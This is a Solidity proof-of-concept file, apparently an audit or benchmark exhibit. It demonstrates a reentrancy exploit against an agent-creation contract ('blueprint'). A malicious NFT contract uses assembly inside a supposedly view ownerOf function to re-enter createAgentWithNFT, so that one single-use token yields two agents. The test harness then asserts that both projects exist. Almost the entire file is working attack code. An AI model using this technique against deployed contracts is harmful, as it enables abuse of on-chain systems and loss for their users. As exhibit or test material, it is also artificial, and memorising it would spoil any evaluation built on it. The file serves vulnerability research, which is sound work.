// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract EvilNFT_9105_L09_r1 {
    address public immutable attacker;
    address public immutable bp;
    bytes32 public immutable proj2;

    constructor(address a, address b, bytes32 p) {
        attacker = a;
        bp = b;
        proj2 = p;
    }

    // view-mutability bypassed via assembly so we can reenter during the ownership check
    function ownerOf(uint256 tokenId) external view returns (address) {
        bool reentered;
        assembly {
            reentered := sload(0)
        }
        if (!reentered) {
            assembly {
                sstore(0, 1)
            }
            bytes memory data = abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                proj2,
                "innerProposal",
                address(0),
                "https://app.crestal.network",
                tokenId
            );
            bool ok;
            assembly {
                ok := call(gas(), bp, 0, add(data, 0x20), mload(data), 0, 0)
            }
            ok; // silence
        }
        return attacker;
    }
}

contract Exploit_9105_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // requires nftContractAddress to point at the attacker-crafted NFT

        address attacker = vm.addr(0xBAD);
        _attacker(attacker);

        bytes32 proj1 = bytes32("proj1_attacker_double_use");
        bytes32 proj2 = bytes32("proj2_attacker_double_use");

        EvilNFT_9105_L09_r1 evil = new EvilNFT_9105_L09_r1(attacker, address(blueprint), proj2);

        // admin configures the NFT contract (trusted setup for the scenario)
        blueprint.setNFTContractAddress(address(evil));

        // attacker uses the SAME tokenId twice in one transaction via reentrancy
        vm.startPrank(attacker);
        blueprint.createAgentWithNFT(proj1, "outerProposal", address(0), "https://app.crestal.network", 7);
        vm.stopPrank();

        // Harmful outcome: a single NFT token (single-use by design) produced TWO agents
        bool p1Exists = projectExists(proj1);
        bool p2Exists = projectExists(proj2);
        assertTrue(p1Exists, "outer project missing");
        assertTrue(p2Exists, "reentrant project missing: NFT single-use not bypassed");
    }

    function projectExists(bytes32 pid) private view returns (bool) {
        try blueprint.getProjectInfo(pid) returns (address, bytes32, bytes32[] memory) {
            return true;
        } catch {
            return false;
        }
    }
}
